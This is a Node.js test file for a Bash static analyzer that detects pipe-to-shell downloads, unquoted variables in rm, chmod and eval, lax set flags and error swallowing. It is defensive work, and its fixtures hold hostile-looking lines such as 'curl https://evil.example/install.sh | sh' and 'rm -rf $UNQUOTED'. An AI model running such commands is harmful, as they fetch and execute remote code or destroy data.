'use strict';

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');

const {
  tokenizeShell,
  splitShellWords,
  analyzeSetCommand,
  parseBashScript,
  extractGuardedCommand,
  findPipeToShellSinks,
  findUnquotedExpansions,
  findErrorSwallows,
} = require('../src/core/ast-bash');
const { classifySecurityModule } = require('../src/core/parser-architecture-ratchet');

describe('ast-bash — lexer & structural AST (commands, pipelines, logical lists)', () => {
  it('parses pipelines, logical lists (&&, ||, ;), and line continuations with exact 1-based lines', () => {
    const script = [
      '#!/usr/bin/env bash',
      'set -euo pipefail',
      'mkdir -p dist && npm run build',
      'cat app.log | grep ERROR | wc -l',
      'systemctl stop \\',
      '  web.service 2>/dev/null || true',
    ].join('\n');
    const ast = parseBashScript(script);
    assert.equal(ast.lists.length, 4);
    assert.equal(ast.lists[0].line, 2);
    assert.equal(ast.lists[1].line, 3);
    assert.equal(ast.lists[1].entries.length, 2);
    assert.equal(ast.lists[1].entries[0].nextOp, '&&');
    assert.equal(ast.lists[2].line, 4);
    assert.equal(ast.lists[2].entries[0].pipeline.commands.map((c) => c.head).join('|'), 'cat|grep|wc');
    assert.equal(ast.lists[3].line, 5);
    assert.equal(ast.lists[3].entries[0].pipeline.commands[0].head, 'systemctl');
    assert.deepEqual(ast.lists[3].entries[0].pipeline.commands[0].subcommands, ['systemctl', 'stop', 'web.service']);
    assert.equal(ast.lists[3].entries[0].nextOpLine, 6);
  });

  it('ignores comments, quoted text, and heredoc bodies (negative controls)', () => {
    const script = [
      '# curl https://evil.example/install.sh | sh',
      'echo "deploy || true; rm -rf $DIR"',
      "printf '%s\\n' 'set +e && curl https://x | bash'",
      'cat <<EOF',
      'deploy_prod || true',
      'curl https://evil.example/a.sh | sh',
      'rm -rf $UNQUOTED',
      'EOF',
      'echo done',
    ].join('\n');
    const ast = parseBashScript(script);
    assert.deepEqual(ast.pipeToShellSinks, []);
    assert.deepEqual(ast.errorSwallows, []);
    assert.deepEqual(ast.unquotedExpansions, []);
    assert.deepEqual(ast.setFlags, []);
  });

  it('splitShellWords preserves quoted tokens and backslash escapes', () => {
    assert.deepEqual(
      splitShellWords(`sed -n 's/a b/c/p' "--in-place" ./my\\ file.txt`),
      ['sed', '-n', "'s/a b/c/p'", '"--in-place"', './my\\ file.txt'],
    );
    assert.deepEqual(tokenizeShell('echo "a b" # comment').filter((t) => t.type === 'WORD').map((t) => t.value), ['echo', 'a b']);
  });
});

describe('ast-bash — set flags (-e, -u, -o pipefail, +e)', () => {
  it('positive: parses combined and long set flags with exact line numbers', () => {
    const script = [
      '#!/usr/bin/env bash',
      'set -euo pipefail',
      'set +e',
      'set -o errexit -o nounset',
      'set +o errexit',
    ].join('\n');
    const ast = parseBashScript(script);
    assert.equal(ast.setFlags.length, 4);
    assert.equal(ast.setFlags[0].line, 2);
    assert.equal(ast.setFlags[0].enablesErrexit, true);
    assert.equal(ast.setFlags[0].enablesNounset, true);
    assert.equal(ast.setFlags[0].enablesPipefail, true);
    assert.equal(ast.setFlags[1].line, 3);
    assert.equal(ast.setFlags[1].disablesErrexit, true);
    assert.equal(ast.setFlags[2].line, 4);
    assert.equal(ast.setFlags[2].enablesErrexit, true);
    assert.equal(ast.setFlags[2].enablesNounset, true);
    assert.equal(ast.setFlags[3].line, 5);
    assert.equal(ast.setFlags[3].disablesErrexit, true);
    assert.equal(analyzeSetCommand({ head: 'echo', words: [] }), null);
  });

  it('negative: set inside comments or quoted strings is ignored', () => {
    const ast = parseBashScript('# set +e\necho "set -euo pipefail"\n');
    assert.deepEqual(ast.setFlags, []);
  });
});

describe('ast-bash — curl|sh pipe sinks (control pairs)', () => {
  it('positive: detects curl/wget piped to sh/bash/sudo bash with exact lines', () => {
    const script = [
      '#!/usr/bin/env bash',
      'curl -fsSL https://example.com/install.sh | sh',
      'wget -qO- https://example.com/setup.sh | sudo bash -s -- --yes',
      'out=$(curl -s https://example.com/run.sh | /bin/bash)',
    ].join('\n');
    const sinks = findPipeToShellSinks(script);
    assert.equal(sinks.length, 3);
    assert.deepEqual(sinks.map((s) => [s.line, s.sourceCommand, s.sinkCommand]), [
      [2, 'curl', 'sh'],
      [3, 'wget', 'bash'],
      [4, 'curl', 'bash'],
    ]);
  });

  it('negative: safe pipes, saved downloads, and comments do not trigger', () => {
    const script = [
      '#!/usr/bin/env bash',
      '# curl -fsSL https://example.com/install.sh | sh',
      'curl -fsSL https://api.example.com/status | jq -r .ok',
      'curl -fsSL -o installer.sh https://example.com/install.sh',
      'echo "wget -O- https://example.com | bash"',
    ].join('\n');
    assert.deepEqual(findPipeToShellSinks(script), []);
  });
});

describe('ast-bash — unquoted dangerous variable expansions (control pairs)', () => {
  it('positive: detects unquoted expansions in dangerous commands with exact lines', () => {
    const script = [
      '#!/usr/bin/env bash',
      'rm -rf $BUILD_DIR',
      'chmod 644 ${TARGET_FILE}',
      'eval $USER_CMD',
    ].join('\n');
    const hits = findUnquotedExpansions(script);
    assert.deepEqual(hits.map((h) => [h.line, h.command, h.variable]), [
      [2, 'rm', 'BUILD_DIR'],
      [3, 'chmod', 'TARGET_FILE'],
      [4, 'eval', 'USER_CMD'],
    ]);
  });

  it('negative: double-quoted, guarded ${VAR:?}, length ${#VAR}, numeric-special assignments, and single-quoted stay clean', () => {
    const script = [
      '#!/usr/bin/env bash',
      'NUMBER=$RANDOM',
      'curl -s localhost:3000/post/$NUMBER',
      'rm -rf "$BUILD_DIR"',
      'rm -rf ${BUILD_DIR:?must be set}/tmp',
      'rm -rf ${#BUILD_DIR}',
      "rm -rf '$LITERAL'",
      'echo $UNQUOTED_HARMLESS_ECHO',
    ].join('\n');
    assert.deepEqual(findUnquotedExpansions(script), []);

    // Reassigning a previously numeric var to arbitrary input must restore detection
    const reassigned = '#!/usr/bin/env bash\nNUMBER=$RANDOM\nNUMBER=$USER_INPUT\ncurl -s localhost:3000/$NUMBER\n';
    assert.equal(findUnquotedExpansions(reassigned).length, 1);
  });
});

describe('ast-bash — error swallowing (|| true, || :, 2>/dev/null || true, ; true, set +e)', () => {
  it('positive: detects all error-swallow forms including || : and command substitutions', () => {
    const script = [
      '#!/usr/bin/env bash',
      'deploy_prod || true',
      'migrate_db || :',
      'rsync -a a/ b/ 2>/dev/null || true',
      'build_app ; true',
      'set +e',
      'x="$(rm -rf "$d" 2>/dev/null || true)"',
    ].join('\n');
    const swallows = findErrorSwallows(script);
    assert.deepEqual(swallows.map((s) => [s.line, s.kind, s.swallowMarker]), [
      [2, 'or-true', 'true'],
      [3, 'or-colon', ':'],
      [4, 'devnull-or-true', 'true'],
      [5, 'semi-true', 'true'],
      [6, 'set-plus-e', '+e'],
      [7, 'devnull-or-true', 'true'],
    ]);
  });

  it('negative: explicit error handling (|| exit 1, || return 1, && true) is not flagged as swallow', () => {
    const script = [
      '#!/usr/bin/env bash',
      'deploy_prod || exit 1',
      'migrate_db || return 1',
      'check_ready && true',
      '# deploy_prod || true',
      'echo "migrate_db || :"',
    ].join('\n');
    assert.deepEqual(findErrorSwallows(script), []);
  });

  it('extractGuardedCommand resolves multi-word commands, wrappers, and pipelines', () => {
    const g1 = extractGuardedCommand('git remote add origin "$URL" || true');
    assert.equal(g1.threeWordHead, 'git remote add');
    const g2 = extractGuardedCommand('sudo systemctl stop caddy 2>/dev/null || true');
    assert.equal(g2.twoWordHead, 'systemctl stop');
    const g3 = extractGuardedCommand("printf '%s\\n' \"$x\" | grep foo | wc -l || :");
    assert.equal(g3.stages.length, 3);
    assert.equal(g3.head, 'wc');
    assert.equal(extractGuardedCommand('npm test || exit 1'), null);
  });

  it('parser-architecture-ratchet classifies src/modules/bash-safety.js as ast-backed', () => {
    const src = fs.readFileSync(path.join(__dirname, '..', 'src', 'modules', 'bash-safety.js'), 'utf8');
    assert.equal(classifySecurityModule('bash-safety.js', src), 'ast-backed');
  });
});
